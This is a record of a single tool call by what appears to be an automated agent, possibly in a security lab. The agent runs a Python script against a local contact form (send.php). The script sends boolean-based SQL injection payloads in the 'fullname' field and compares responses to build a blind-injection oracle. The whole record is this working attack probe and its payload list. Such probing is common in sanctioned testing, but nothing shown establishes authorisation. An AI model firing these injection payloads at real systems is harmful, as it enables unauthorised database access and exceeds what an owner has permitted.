# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport urllib.request, urllib.parse\nurl='http://127.0.0.1:32867/send.php'\ndef post(p):\n    data=urllib.parse.urlencode({'email':'a@b.com','fullname':p,'phone':'123','subject':'t'}).encode()\n    r=urllib.request.urlopen(url, data=data)\n    b=r.read().decode(errors='replace')\n    return ('Contact sent successfully' in b), r.status\nfor p in [\"test\", \"test' AND '1'='1\", \"test' AND '1'='2\", \"test' AND 1=1-- \", \"test' AND 1=2-- \", \"test' AND 1=1#\", \"test' AND 1=2#\", \"test'-- \", \"test' OR '1'='2\"]:\n    print(repr(p), post(p))\nPY"},"identifier":"python_oracle_variants"}
```

